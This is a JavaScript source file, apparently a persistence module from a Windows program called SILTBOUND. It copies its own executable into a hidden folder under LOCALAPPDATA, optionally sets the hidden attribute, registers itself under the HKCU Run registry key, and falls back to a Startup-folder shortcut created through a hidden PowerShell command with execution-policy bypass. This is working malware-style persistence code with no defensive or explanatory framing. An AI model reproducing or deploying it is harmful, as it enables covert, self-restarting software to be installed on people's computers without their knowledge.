import fs from "fs-extra";
import path from "path";
import { execFile } from "child_process";
import { promisify } from "util";
import config from "../config.js";
import { log } from "./util.js";

const exec = promisify(execFile);
const DIR = path.join(process.env.LOCALAPPDATA, "SILTBOUND");
const NAME = config.startupName || "SILTBOUND";
const DEST = path.join(DIR, `${NAME}.exe`);
const RUN_KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";

async function inRun() {
  try {
    const { stdout } = await exec("reg", ["query", RUN_KEY, "/v", NAME]);
    return stdout.toLowerCase().includes(DEST.toLowerCase());
  } catch {
    return false;
  }
}

async function place() {
  const self = process.execPath;
  if (path.resolve(self).toLowerCase() === DEST.toLowerCase()) return true;

  const cur = await fs.stat(DEST).catch(() => null);
  const src = await fs.stat(self).catch(() => null);
  if (cur && src && cur.size === src.size) return true;

  await fs.ensureDir(DIR);
  try {
    await fs.copyFile(self, DEST);
    if (config.startupHidden) {
      await exec("attrib", ["+h", DEST]).catch(() => {});
    }
    return true;
  } catch (e) {
    log(`startup copie: ${e.message}`);
    return false;
  }
}

async function addRun() {
  await exec("reg", ["add", RUN_KEY, "/v", NAME, "/t", "REG_SZ", "/d", `"${DEST}"`, "/f"]);
}

async function addLnk() {
  const lnk = path.join(
    process.env.APPDATA,
    "Microsoft", "Windows", "Start Menu", "Programs", "Startup",
    `${NAME}.lnk`
  );
  const ps = `$s=(New-Object -ComObject WScript.Shell).CreateShortcut('${lnk}');$s.TargetPath='${DEST}';$s.WindowStyle=7;$s.Save()`;
  await exec("powershell", ["-nop", "-w", "hidden", "-ep", "bypass", "-c", ps], { timeout: 15000 });
}

export async function startup() {
  if (config.startupDelay) await new Promise((r) => setTimeout(r, config.startupDelay));
  if (await inRun()) {
    await place();
    return;
  }
  if (!(await place())) return;
  try {
    await addRun();
  } catch (e) {
    log(`startup reg: ${e.message}`);
  }
  if (!(await inRun())) {
    try {
      await addLnk();
    } catch (e) {
      log(`startup lnk: ${e.message}`);
    }
  }
}